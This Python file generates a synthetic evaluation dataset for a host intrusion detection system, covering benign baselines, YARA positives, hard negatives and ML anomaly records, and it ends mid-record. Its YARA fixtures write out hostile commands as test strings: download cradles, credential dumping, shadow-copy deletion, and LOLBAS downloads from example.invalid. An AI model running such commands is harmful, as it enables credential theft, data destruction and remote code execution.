"""Deterministic synthetic evaluation dataset & manifest generator for HIDS.

IMPORTANT SAFETY & INTERPRETATION NOTICE:
- Every file fixture and behavioral record here is 100% synthetic and inert.
- No real malware, exploit shellcode, or executable payloads are generated or run.
- Training baseline records (`Host-Train-A`, `T1_baseline`) and evaluation records
  (`Host-Eval-B` / `Host-Eval-C`, `T2_eval`) are separated by host group and time
  period at generation time.
- Synthetic results validate code paths, attribution, persistence, integrity checks,
  and guardrails ONLY; they do NOT measure real-world malware or zero-day efficacy.
"""

from __future__ import annotations

import hashlib
import json
import os
from typing import Any, Dict, List, Set, Tuple

DATASET_VERSION = "1.0.0"
SCHEMA_VERSION = "1.0"
GENERATOR_SEED = 20261201

VALIDATION_DISCLAIMER = (
    "Synthetic dataset validates HIDS pipeline behavior, attribution, persistence, "
    "fail-closed controls, and integrity checks. It does NOT establish real-world "
    "malware detection rates or zero-day production effectiveness."
)


def build_ml_training_baseline() -> Tuple[List[Dict[str, Any]], List[List[Dict[str, Any]]], List[Dict[str, Any]]]:
    """Generate analyst-reviewed benign baseline data on Host-Train-A / T1_baseline.

    Returns:
        (if_events, lstm_sequences, manifest_records)
    """
    if_events: List[Dict[str, Any]] = []
    manifest_records: List[Dict[str, Any]] = []

    base_patterns = [
        ("svchost.exe", "services.exe", r"C:\Windows\System32\svchost.exe", r"C:\Windows\System32\services.exe", "svchost.exe -k netsvcs", 68000, 9, 1, "valid"),
        ("explorer.exe", "userinit.exe", r"C:\Windows\explorer.exe", r"C:\Windows\System32\userinit.exe", "explorer.exe", 4200000, 9, 0, "valid"),
        ("chrome.exe", "explorer.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Windows\explorer.exe", "chrome.exe --no-sandbox=0", 2800000, 10, 2, "valid"),
        ("msedge.exe", "explorer.exe", r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", r"C:\Windows\explorer.exe", "msedge.exe --type=renderer", 2950000, 11, 2, "valid"),
        ("notepad.exe", "explorer.exe", r"C:\Windows\System32\notepad.exe", r"C:\Windows\explorer.exe", "notepad.exe readme.txt", 210000, 11, 0, "valid"),
        ("code.exe", "explorer.exe", r"C:\Program Files\VSCode\Code.exe", r"C:\Windows\explorer.exe", "Code.exe --folder-uri docs", 3500000, 13, 1, "valid"),
        ("git.exe", "code.exe", r"C:\Program Files\Git\cmd\git.exe", r"C:\Program Files\VSCode\Code.exe", "git.exe fetch origin", 48000, 14, 1, "valid"),
        ("python.exe", "code.exe", r"C:\Python313\python.exe", r"C:\Program Files\VSCode\Code.exe", "python.exe scripts\\check.py", 110000, 15, 0, "valid"),
        ("msiexec.exe", "services.exe", r"C:\Windows\System32\msiexec.exe", r"C:\Windows\System32\services.exe", "msiexec.exe /V", 145000, 16, 0, "valid"),
        ("trustedinstaller.exe", "services.exe", r"C:\Windows\servicing\TrustedInstaller.exe", r"C:\Windows\System32\services.exe", "TrustedInstaller.exe", 190000, 17, 0, "valid"),
        ("taskhostw.exe", "svchost.exe", r"C:\Windows\System32\taskhostw.exe", r"C:\Windows\System32\svchost.exe", "taskhostw.exe", 95000, 12, 0, "valid"),
        ("wininit.exe", "smss.exe", r"C:\Windows\System32\wininit.exe", r"C:\Windows\System32\smss.exe", "wininit.exe", 160000, 8, 0, "valid"),
    ]

    idx = 0
    for cycle in range(5):
        for proc, parent, path, p_path, cmd, size_b, hour_b, conns_cnt, signer in base_patterns:
            idx += 1
            hour = (hour_b + cycle) % 10 + 8  # strictly daytime 08..17
            size_bytes = size_b + cycle * 4096
            conns = [{"raddr": ("127.0.0.1", 8080 + j)} for j in range(conns_cnt)]
            ev = {
                "id": f"TRAIN-IF-{idx:03d}",
                "source": "process",
                "action": "process_created",
                "name": proc,
                "process_name": proc,
                "parent_name": parent,
                "parent_path": p_path,
                "path": path,
                "command_line": cmd,
                "size_bytes": size_bytes,
                "hour": hour,
                "connections": conns,
                "signer_status": signer,
                "data_availability": {"connections": "AVAILABLE", "parent_ancestry": "AVAILABLE"},
                "analyst_reviewed": True,
                "label": "benign",
                "risk_score": 5,
                "host_group": "Host-Train-A",
                "time_period": "T1_baseline",
                "partition": "train",
            }
            if_events.append(ev)
            manifest_records.append({
                "id": ev["id"],
                "group": "training_baseline",
                "partition": "train",
                "host_group": "Host-Train-A",
                "time_period": "T1_baseline",
                "label": "benign",
                "expected_detector": "none",
                "expected_behavior": "baseline_training_only",
                "rationale": f"Analyst-reviewed benign workstation activity ({parent} -> {proc}).",
                "expected_provenance": {"source": "baseline_calibration"},
                "sample": {
                    "process_name": proc,
                    "parent_name": parent,
                    "size_bytes": size_bytes,
                    "hour": hour,
                    "connections": conns,
                    "signer_status": signer,
                },
            })

    # Also include benign workstation static files scanned on Host-Train-A / T1_baseline
    # so Isolation Forest models benign file-size & file-attribute norms cleanly.
    file_patterns = [
        ("release_notes.md", r"C:\Workstation\Docs\release_notes.md", 120, 9),
        ("settings.json", r"C:\Workstation\Config\settings.json", 85, 10),
        ("deploy_helper.ps1", r"C:\Workstation\Admin\deploy_helper.ps1", 210, 11),
        ("check_service.cmd", r"C:\Workstation\Admin\check_service.cmd", 140, 14),
        ("backup_job.bat", r"C:\Workstation\Admin\backup_job.bat", 180, 13),
        ("asset_manifest.bin", r"C:\Workstation\Assets\asset_manifest.bin", 90, 15),
    ]
    for fcycle in range(6):
        for fname, fpath, fsize, fhour in file_patterns:
            idx += 1
            ev = {
                "id": f"TRAIN-FILE-{idx:03d}",
                "source": "file",
                "action": "CREATED",
                "name": fname,
                "path": fpath,
                "ml_eval_path": fpath,
                "size_bytes": fsize + fcycle * 24,
                "hour": fhour + fcycle,
                "connections": [],
                "signer_status": "not_applicable",
                "data_availability": {"file_read": "AVAILABLE"},
                "analyst_reviewed": True,
                "label": "benign",
                "risk_score": 0,
                "host_group": "Host-Train-A",
                "time_period": "T1_baseline",
                "partition": "train",
            }
            if_events.append(ev)
            manifest_records.append({
                "id": ev["id"],
                "group": "training_baseline",
                "partition": "train",
                "host_group": "Host-Train-A",
                "time_period": "T1_baseline",
                "label": "benign",
                "expected_detector": "none",
                "expected_behavior": "baseline_file_training_only",
                "rationale": f"Analyst-reviewed benign workstation static file ({fname}).",
                "expected_provenance": {"source": "baseline_calibration"},
                "sample": {
                    "process_name": fname,
                    "parent_name": "unknown",
                    "size_bytes": ev["size_bytes"],
                    "hour": ev["hour"],
                    "connections": [],
                    "signer_status": "not_applicable",
                },
            })

    # Benign behavioral sequences using LSTMSequenceFeatureExtractor vocabulary:
    # PROC_START, FILE_EXEC, FILE_WRITE, REG_PERSIST, NET_CONN, PROC_TERM, MISSING_GAP
    # Common legitimate cycles: process start -> file exec/write -> process term, or process -> file -> net -> term.
    benign_token_cycles = [
        [("process", "process_created", "explorer.exe"), ("file", "file_executed", "notepad.exe"), ("file", "file_created", "notes.txt"), ("process", "process_terminated", "notepad.exe")],
        [("process", "process_created", "chrome.exe"), ("network", "network_connect", "chrome.exe"), ("file", "file_created", "cache.dat"), ("process", "process_terminated", "chrome.exe")],
        [("process", "process_created", "code.exe"), ("process", "process_created", "git.exe"), ("file", "file_created", "index"), ("process", "process_terminated", "git.exe")],
        [("process", "process_created", "svchost.exe"), ("file", "file_executed", "taskhostw.exe"), ("process", "process_terminated", "taskhostw.exe"), ("process", "process_created", "svchost.exe")],
        [("process", "process_created", "msiexec.exe"), ("file", "file_created", "app.dll"), ("file", "file_executed", "trustedinstaller.exe"), ("process", "process_terminated", "msiexec.exe")],
    ]
    lstm_sequences: List[List[Dict[str, Any]]] = []
    for rep in range(6):
        for s_idx, template in enumerate(benign_token_cycles, start=1):
            seq_events = [
                {
                    "source": src,
                    "action": act,
                    "name": pname,
                    "process_name": pname,
                    "analyst_reviewed": True,
                    "label": "benign",
                    "risk_score": 5,
                    "host_group": "Host-Train-A",
                    "time_period": "T1_baseline",
                }
                for (src, act, pname) in template
            ]
            lstm_sequences.append(seq_events)
            rec_id = f"TRAIN-LSTM-{rep * len(benign_token_cycles) + s_idx:03d}"
            manifest_records.append({
                "id": rec_id,
                "group": "training_baseline",
                "partition": "train",
                "host_group": "Host-Train-A",
                "time_period": "T1_baseline",
                "label": "benign",
                "expected_detector": "none",
                "expected_behavior": "baseline_sequence_training_only",
                "rationale": "Benign recurring workstation behavioral event sequence.",
                "expected_provenance": {"source": "baseline_calibration"},
                "sequence": [(s, a) for s, a, _ in template],
            })

    return if_events, lstm_sequences, manifest_records


def build_group_a_yara_positives() -> List[Dict[str, Any]]:
    """Build five inert positive fixtures for every active YARA rule."""
    variants = {
        "RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01": [
            "powershell.exe -NoProfile -WindowStyle Hidden -Command Invoke-Expression Net.WebClient DownloadString",
            "POWERSHELL -w hidden -nop IEX DownloadString System.Net.WebClient",
            "powershell -NoProfile -EncodedCommand none; Invoke-Expression; DownloadString Net.WebClient",
            "PowerShell.exe -WindowStyle hidden IEX (New-Object Net.WebClient).DownloadString",
            "powershell -nop -w hidden IEX DownloadString Net.WebClient",
        ],
        "RULE_SCRIPT_OBFUSCATED_ENCODED_01": ["powershell.exe -EncodedCommand UABhAHk=", "POWERSHELL -enc ZQB4AGUA", "powershell -encodedcommand synthetic", "powershell.exe -enc ZXhlY3V0ZQ==", "POWERSHELL -w hidden -enc QUI="],
        "RULE_SCRIPT_GENERIC_DOWNLOADER_01": ["IEX DownloadString Net.WebClient", "Invoke-Expression DownloadString System.Net.WebClient", "iex (New-Object Net.WebClient).DownloadString", "IEX; DownloadString; Net.WebClient", "Invoke-Expression DownloadString Net.WebClient"],
        "RULE_PE_PROCESS_INJECTION_LOADER_01": ["MZ VirtualAlloc WriteProcessMemory CreateRemoteThread", "MZ NtUnmapViewOfSection VirtualAlloc WriteProcessMemory", "MZ VirtualAllocEx WriteProcessMemory CreateRemoteThread", "MZ VirtualAlloc WriteProcessMemory CreateRemoteThread", "MZ NtUnmapViewOfSection VirtualAlloc WriteProcessMemory"],
        "RULE_PE_SUSPICIOUS_TOOL_MARKERS_01": ["MZ mimikatz synthetic", "MZ cobaltstrike synthetic", "MZ meterpreter synthetic", "MZ empire agent synthetic", "MZ powershell_empire synthetic"],
        "RULE_PERSISTENCE_STARTUP_AUTORUN_01": [r"CurrentVersion\Run powershell.exe", r"CurrentVersion\RunOnce cmd.exe /c", r"Programs\Startup wscript.exe", r"schtasks.exe /create powershell.exe", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run %TEMP%\sample.js"],
        "RULE_CREDENTIAL_ACCESS_DUMP_01": ["sekurlsa::logonpasswords", "procdump.exe lsass.exe", "comsvcs.dll MiniDump", "reg.exe save hklm\\sam", "lsass.exe MiniDumpWriteDump"],
        "RULE_RANSOMWARE_INHIBIT_RECOVERY_01": ["vssadmin.exe delete shadows /all /quiet", "bcdedit /set {default} bootstatuspolicy ignoreallfailures", "bcdedit /set {default} recoveryenabled no", "wbadmin delete catalog -quiet", "vssadmin delete shadows /quiet"],
        "RULE_RANSOMWARE_NOTE_INDICATORS_01": ["readme_for_your_files your files have been encrypted", "paybitcoin .onion", "decrypt your files .onion", "your files have been encrypted paybitcoin", "readme_for_your_files decrypt your files"],
        "RULE_DROPPER_LOLBAS_UTILITIES_01": ["certutil.exe -urlcache -split -f https://example.invalid/a", "bitsadmin.exe /transfer job https://example.invalid/b", "mshta.exe https://example.invalid/c", "mshta.exe vbscript:synthetic", "regsvr32.exe /s /u /i:https://example.invalid/d"],
        "RULE_OFFENSIVE_TOOLING_NAMES_01": ["mimikatz.exe synthetic", "bloodhound.exe synthetic", "cobaltstrike synthetic", "meterpreter synthetic", "mimikatz cobaltstrike meterpreter"],
        "RULE_SPYWARE_BROWSER_CREDENTIAL_THEFT_01": ["Login Data Local State CryptUnprotectData", "Chrome Login Data Local State CryptUnprotectData", "logins.json key4.db sqlite3_open", "Firefox logins.json key4.db sqlite3_open", "Login Data CryptUnprotectData Local State"],
        "RULE_SPYWARE_KEYLOG_EXFIL_01": ["GetAsyncKeyState keylog WinHttpSendRequest", "SetWindowsHookEx keylog smtp", "GetAsyncKeyState keylog connect", "SetWindowsHookEx keylog WinHttpSendRequest", "keylog smtp GetAsyncKeyState"],
        "RULE_TROJAN_REMOTE_ACCESS_01": ["CreateProcessA InternetOpenUrl CurrentVersion\\Run", "ShellExecute WinHttpConnect schtasks /create", "CreateProcessA WinHttpConnect CurrentVersion\\Run", "ShellExecute InternetOpenUrl schtasks /create", "CreateProcessA InternetOpenUrl schtasks /create"],
        "RULE_TROJAN_DOWNLOAD_EXECUTE_01": ["URLDownloadToFile CreateProcess", "DownloadFile Invoke-Expression", "URLDownloadToFile ShellExecute", "DownloadFile CreateProcess", "URLDownloadToFile Invoke-Expression"],
        "RULE_ANDROID_SMS_SPYWARE_01": [
            "android.provider.Telephony.SMS_RECEIVED android.permission.SEND_SMS android.permission.READ_SMS DexClassLoader",
            "android.provider.Telephony.SMS_RECEIVED android.permission.SEND_SMS android.permission.READ_SMS HttpURLConnection",
            "android.permission.SEND_SMS android.provider.Telephony.SMS_RECEIVED android.permission.READ_SMS DexClassLoader",
            "android.permission.READ_SMS DexClassLoader android.provider.Telephony.SMS_RECEIVED android.permission.SEND_SMS",
            "android.permission.SEND_SMS android.permission.READ_SMS android.provider.Telephony.SMS_RECEIVED HttpURLConnection",
        ],
        "RULE_ANDROID_DYNAMIC_PAYLOAD_01": [
            "DexClassLoader android.permission.BIND_ACCESSIBILITY_SERVICE android.permission.SYSTEM_ALERT_WINDOW",
            "PathClassLoader android.permission.SYSTEM_ALERT_WINDOW android.intent.action.BOOT_COMPLETED",
            "DexClassLoader android.permission.SYSTEM_ALERT_WINDOW android.intent.action.BOOT_COMPLETED",
            "PathClassLoader android.permission.BIND_ACCESSIBILITY_SERVICE android.permission.SYSTEM_ALERT_WINDOW",
            "DexClassLoader android.permission.BIND_ACCESSIBILITY_SERVICE android.permission.SYSTEM_ALERT_WINDOW android.intent.action.BOOT_COMPLETED",
        ],
    }
    categories = {
        "RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01": "scripts", "RULE_SCRIPT_OBFUSCATED_ENCODED_01": "scripts", "RULE_SCRIPT_GENERIC_DOWNLOADER_01": "scripts",
        "RULE_PE_PROCESS_INJECTION_LOADER_01": "pe_files", "RULE_PE_SUSPICIOUS_TOOL_MARKERS_01": "pe_files",
        "RULE_PERSISTENCE_STARTUP_AUTORUN_01": "persistence", "RULE_CREDENTIAL_ACCESS_DUMP_01": "credentials",
        "RULE_RANSOMWARE_INHIBIT_RECOVERY_01": "ransomware", "RULE_RANSOMWARE_NOTE_INDICATORS_01": "ransomware",
        "RULE_DROPPER_LOLBAS_UTILITIES_01": "droppers", "RULE_OFFENSIVE_TOOLING_NAMES_01": "tooling",
        "RULE_SPYWARE_BROWSER_CREDENTIAL_THEFT_01": "spyware", "RULE_SPYWARE_KEYLOG_EXFIL_01": "spyware",
        "RULE_TROJAN_REMOTE_ACCESS_01": "trojans", "RULE_TROJAN_DOWNLOAD_EXECUTE_01": "trojans",
        "RULE_ANDROID_SMS_SPYWARE_01": "android_malware", "RULE_ANDROID_DYNAMIC_PAYLOAD_01": "android_malware",
    }
    records = []
    for rule_index, (rule, contents) in enumerate(variants.items(), start=1):
        for variant_index, content in enumerate(contents, start=1):
            fixture_content = (
                "MZ# SYNTHETIC INERT HIDS TEST FIXTURE (NON-EXECUTABLE)\n" + content[2:] + "\n"
                if rule.startswith("RULE_PE_")
                else "# SYNTHETIC INERT HIDS TEST FIXTURE (NON-EXECUTABLE)\n" + content + "\n"
            )
            records.append({
                "id": f"A{rule_index:02d}_{variant_index}_inert",
                "group": "A_yara_positives", "partition": "eval",
                "host_group": "Host-Eval-B", "time_period": "T2_eval",
                "label": "malicious_synthetic_marker", "expected_detector": "yara",
                "expected_rule": rule, "expected_category": categories[rule],
                "expected_behavior": "alert_and_skip_ml",
                "rationale": f"Inert synthetic positive variant {variant_index} for {rule}.",
                "expected_provenance": {"detection_source": "yara", "rule": rule},
                "filename": f"inert_{rule.lower()}_{variant_index}.txt",
                "content": fixture_content,
            })
    return records


def build_group_b_yara_hard_negatives() -> List[Dict[str, Any]]:
    """Group B: Hard negative lookalikes that must NOT fire YARA rules."""
    return [
        {
            "id": "B01_ps_encoding_utf8",
            "group": "B_yara_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Legitimate PowerShell script passing -Encoding UTF8 must not match -enc rule.",
            "expected_provenance": {"detection_source": "none"},
            "filename": "rotate_logs_utf8.ps1",
            "content": (
                "# Legitimate nightly log archival script\n"
                "powershell.exe -NoLogo -Command \"Get-Content C:\\Logs\\app.log | Set-Content -Encoding UTF8 C:\\Logs\\app_utf8.log\"\n"
            ),
        },
        {
            "id": "B02_security_docs_prose",
            "group": "B_yara_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Training notes mentioning mimikatz, bloodhound, and FromBase64String without executable invocation.",
            "expected_provenance": {"detection_source": "none"},
            "filename": "soc_playbook_notes.md",
            "content": (
                "# Analyst Reference Notes\n"
                "Monitor hosts for unauthorized credential tools such as mimikatz or bloodhound during red-team exercises.\n"
                "Base64 helpers like FromBase64String require visible context review when debugging UTF-8 decoding.\n"
            ),
        },
        {
            "id": "B03_admin_schtasks_maintenance",
            "group": "B_yara_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Benign scheduled task maintenance command using powershell without hidden/temp evasion flags.",
            "expected_provenance": {"detection_source": "none"},
            "filename": "setup_maintenance_task.bat",
            "content": (
                "@echo off\n"
                "REM Scheduled maintenance check\n"
                "schtasks /create /tn \"DailyDiskHealthCheck\" /sc daily /st 02:00 /tr \"powershell.exe -NoLogo -File C:\\ProgramData\\Admin\\disk_check.ps1\"\n"
            ),
        },
        {
            "id": "B04_benign_certutil_verify",
            "group": "B_yara_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Legitimate PKI certificate validation using certutil -verify without -urlcache.",
            "expected_provenance": {"detection_source": "none"},
            "filename": "verify_tls_chain.cmd",
            "content": (
                "REM Validate internal root CA certificate\n"
                "certutil.exe -verify -urlfetch C:\\ProgramData\\Certs\\internal_root.cer\n"
            ),
        },
        {
            "id": "B05_suspicious_filename_benign_json",
            "group": "B_yara_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Suspicious filename carrying completely benign configuration JSON content.",
            "expected_provenance": {"detection_source": "none"},
            "filename": "invoice_dropper_mimikatz_sample.exe.json",
            "content": '{"artifact_type": "benign_placeholder", "verified": true, "notes": "safe fixture"}\n',
        },
        {
            "id": "B06_benign_mz_game_header",
            "group": "B_yara_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Benign PE placeholder mentioning Age of Empires and VirtualAlloc without process-injection pair.",
            "expected_provenance": {"detection_source": "none"},
            "filename": "aoe_launcher_stub.bin",
            "content": "MZ_BENIGN_HEADER Age of Empires Savegame Helper VirtualAlloc HeapAlloc",
        },
        {
            "id": "B07_ps_chocolatey_https_installer",
            "group": "B_yara_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Benign Chocolatey-style HTTPS bootstrap command must not fire generic HTTP downloader rule.",
            "expected_provenance": {"detection_source": "none"},
            "filename": "install_choco_https.ps1",
            "content": (
                "Set-ExecutionPolicy Bypass -Scope Process -Force; "
                "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\n"
            ),
        },
    ]


def build_group_c_ml_positives() -> List[Dict[str, Any]]:
    """Group C: ML anomaly positives (strictly non-YARA synthetic behavioral events/chains)."""
    return [
        {
            "id": "C01_if_unsigned_temp_exfil",
            "group": "C_ml_anomaly_positives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "anomalous",
            "expected_detector": "isolation_forest",
            "expected_behavior": "alert_only_no_containment",
            "rationale": "Unsigned off-hours process launched from AppData\\Temp by Office parent with external sockets.",
            "expected_provenance": {"detection_source": "isolation_forest", "model": "isolation_forest"},
            "event": {
                "id": "C01_if_unsigned_temp_exfil",
                "source": "process",
                "action": "process_created",
                "name": "telemetry_sync_v9.exe",
                "process_name": "telemetry_sync_v9.exe",
                "parent_name": "winword.exe",
                "parent_path": r"C:\Program Files\Microsoft Office\winword.exe",
                "path": r"C:\Users\eval_user\AppData\Local\Temp\telemetry_sync_v9.exe",
                "command_line": "telemetry_sync_v9.exe --stage-sync 8A9F2C4E7B1D5036FA7291EC4B",
                "size_bytes": 18500000,
                "hour": 3,
                "connections": [
                    {"raddr": ("198.51.100.44", 4444)},
                    {"raddr": ("203.0.113.77", 8443)},
                    {"raddr": ("192.0.2.99", 9001)},
                ],
                "signer_status": "unsigned",
                "data_availability": {"connections": "AVAILABLE", "parent_ancestry": "AVAILABLE"},
                "host_group": "Host-Eval-B",
                "time_period": "T2_eval",
            },
        },
        {
            "id": "C02_if_unusual_ancestry_public_dir",
            "group": "C_ml_anomaly_positives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "anomalous",
            "expected_detector": "isolation_forest",
            "expected_behavior": "alert_only_no_containment",
            "rationale": "Spreadsheet parent launching unsigned Temp binary at 01:00 with outbound external ports.",
            "expected_provenance": {"detection_source": "isolation_forest", "model": "isolation_forest"},
            "event": {
                "id": "C02_if_unusual_ancestry_public_dir",
                "source": "process",
                "action": "process_created",
                "name": "conhost_worker_99.exe",
                "process_name": "conhost_worker_99.exe",
                "parent_name": "excel.exe",
                "parent_path": r"C:\Program Files\Microsoft Office\excel.exe",
                "path": r"C:\Users\eval_user\AppData\Local\Temp\conhost_worker_99.exe",
                "command_line": "conhost_worker_99.exe --silent --blob 3F9A8C7D2E1B4065",
                "size_bytes": 24000000,
                "hour": 1,
                "connections": [
                    {"raddr": ("198.51.100.88", 5555)},
                    {"raddr": ("203.0.113.12", 443)},
                ],
                "signer_status": "unsigned",
                "data_availability": {"connections": "AVAILABLE", "parent_ancestry": "AVAILABLE"},
                "host_group": "Host-Eval-B",
                "time_period": "T2_eval",
            },
        },
        {
            "id": "C03_if_missing_net_telemetry_suspect",
            "group": "C_ml_anomaly_positives",
            "partition": "eval",
            "host_group": "Host-Eval-C",
            "time_period": "T2_eval",
            "label": "anomalous",
            "expected_detector": "isolation_forest",
            "expected_behavior": "alert_only_no_containment",
            "rationale": "Anomalous off-hours unsigned Office child in Temp evaluated while network telemetry is unavailable.",
            "expected_provenance": {"detection_source": "isolation_forest", "model": "isolation_forest"},
            "event": {
                "id": "C03_if_missing_net_telemetry_suspect",
                "source": "process",
                "action": "process_created",
                "name": "staging_drop_helper.exe",
                "process_name": "staging_drop_helper.exe",
                "parent_name": "outlook.exe",
                "parent_path": r"C:\Program Files\Microsoft Office\outlook.exe",
                "path": r"C:\Users\eval_c\AppData\Local\Temp\staging_drop_helper.exe",
                "command_line": "staging_drop_helper.exe --unpack 9C7E4A1B8D3F206E54",
                "size_bytes": 32000000,
                "hour": 4,
                "connections": [],
                "signer_status": "unsigned",
                "data_availability": {
                    "connections": "UNAVAILABLE (simulated_degraded_net_sensor)",
                    "parent_ancestry": "AVAILABLE",
                },
                "host_group": "Host-Eval-C",
                "time_period": "T2_eval",
            },
        },
        {
            "id": "C04_lstm_persistence_outbound_chain",
            "group": "C_ml_anomaly_positives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "anomalous",
            "expected_detector": "lstm",
            "expected_behavior": "alert_only_no_containment",
            "rationale": "Unusual multi-step sequence: missing gap -> file write -> registry persistence -> outbound network.",
            "expected_provenance": {"detection_source": "lstm", "model": "lstm_sequence"},
            "session_key": "sess_eval_c04",
            "sequence": [
                {"source": "missing", "action": "telemetry_gap", "is_gap": True, "name": "doc_macro_host.exe", "process_name": "doc_macro_host.exe", "parent_name": "winword.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 90000, "hour": 14, "connections": [], "signer_status": "valid"},
                {"source": "registry", "action": "registry_set", "name": "persist_autorun_sim.exe", "process_name": "persist_autorun_sim.exe", "parent_name": "doc_macro_host.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 95000, "hour": 14, "connections": [], "signer_status": "valid"},
                {"source": "registry", "action": "registry_set", "name": "persist_autorun_sim2.exe", "process_name": "persist_autorun_sim2.exe", "parent_name": "doc_macro_host.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 95000, "hour": 14, "connections": [], "signer_status": "valid"},
                {"source": "network", "action": "network_connect", "name": "outbound_beacon_sim.exe", "process_name": "outbound_beacon_sim.exe", "parent_name": "persist_autorun_sim.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 92000, "hour": 14, "connections": [{"raddr": ("192.0.2.50", 8443)}], "signer_status": "valid"},
            ],
        },
        {
            "id": "C05_lstm_discovery_exfil_chain",
            "group": "C_ml_anomaly_positives",
            "partition": "eval",
            "host_group": "Host-Eval-C",
            "time_period": "T2_eval",
            "label": "anomalous",
            "expected_detector": "lstm",
            "expected_behavior": "alert_only_no_containment",
            "rationale": "Anomalous lateral/collection chain transitioning registry persistence -> gap -> outbound transfer.",
            "expected_provenance": {"detection_source": "lstm", "model": "lstm_sequence"},
            "session_key": "sess_eval_c05",
            "sequence": [
                {"source": "file", "action": "file_created", "name": "bundle_archive_sim.exe", "process_name": "bundle_archive_sim.exe", "parent_name": "svchost.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 110000, "hour": 15, "connections": [], "signer_status": "valid"},
                {"source": "registry", "action": "registry_set", "name": "task_reg_sim.exe", "process_name": "task_reg_sim.exe", "parent_name": "bundle_archive_sim.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 110000, "hour": 15, "connections": [], "signer_status": "valid"},
                {"source": "missing", "action": "telemetry_gap", "is_gap": True, "name": "gap_sim.exe", "process_name": "gap_sim.exe", "parent_name": "task_reg_sim.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 110000, "hour": 15, "connections": [], "signer_status": "valid"},
                {"source": "network", "action": "network_connect", "name": "http_exfil_sim.exe", "process_name": "http_exfil_sim.exe", "parent_name": "gap_sim.exe", "path": r"C:\Windows\System32\svchost.exe", "size_bytes": 110000, "hour": 15, "connections": [{"raddr": ("198.51.100.77", 443)}], "signer_status": "valid"},
            ],
        },
    ]


def build_group_d_ml_hard_negatives() -> List[Dict[str, Any]]:
    """Group D: ML hard negatives on Host-Eval-B / Host-Eval-C during T2_eval."""
    return [
        {
            "id": "D01_admin_backup_workflow",
            "group": "D_ml_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Benign scheduled maintenance workflow matching normal system footprint.",
            "expected_provenance": {"detection_source": "none"},
            "event": {
                "id": "D01_admin_backup_workflow",
                "source": "process",
                "action": "process_created",
                "name": "taskhostw.exe",
                "process_name": "taskhostw.exe",
                "parent_name": "svchost.exe",
                "parent_path": r"C:\Windows\System32\svchost.exe",
                "path": r"C:\Windows\System32\taskhostw.exe",
                "command_line": "taskhostw.exe /Schedule DailyIndex",
                "size_bytes": 128000,
                "hour": 11,
                "connections": [],
                "signer_status": "valid",
                "data_availability": {"connections": "AVAILABLE", "parent_ancestry": "AVAILABLE"},
                "host_group": "Host-Eval-B",
                "time_period": "T2_eval",
            },
        },
        {
            "id": "D02_developer_build_cycle",
            "group": "D_ml_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Developer build/test event sequence following learned benign grammar.",
            "expected_provenance": {"detection_source": "none"},
            "session_key": "sess_eval_d02",
            "sequence": [
                {"source": "process", "action": "process_created", "name": "code.exe", "process_name": "code.exe", "parent_name": "explorer.exe", "parent_path": r"C:\Windows\explorer.exe", "path": r"C:\Program Files\VSCode\Code.exe", "command_line": "Code.exe --workspace eval_repo", "size_bytes": 3620000, "hour": 14, "connections": [{"raddr": ("127.0.0.1", 5000)}], "signer_status": "valid"},
                {"source": "process", "action": "process_created", "name": "git.exe", "process_name": "git.exe", "parent_name": "code.exe", "parent_path": r"C:\Program Files\VSCode\Code.exe", "path": r"C:\Program Files\Git\cmd\git.exe", "command_line": "git.exe status --porcelain", "size_bytes": 59000, "hour": 14, "connections": [], "signer_status": "valid"},
                {"source": "file", "action": "file_created", "name": "git.exe", "process_name": "git.exe", "parent_name": "code.exe", "parent_path": r"C:\Program Files\VSCode\Code.exe", "path": r"C:\Program Files\Git\cmd\git.exe", "command_line": "git.exe status --porcelain", "size_bytes": 59000, "hour": 14, "connections": [], "signer_status": "valid"},
            ],
        },
        {
            "id": "D03_signed_software_installer",
            "group": "D_ml_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
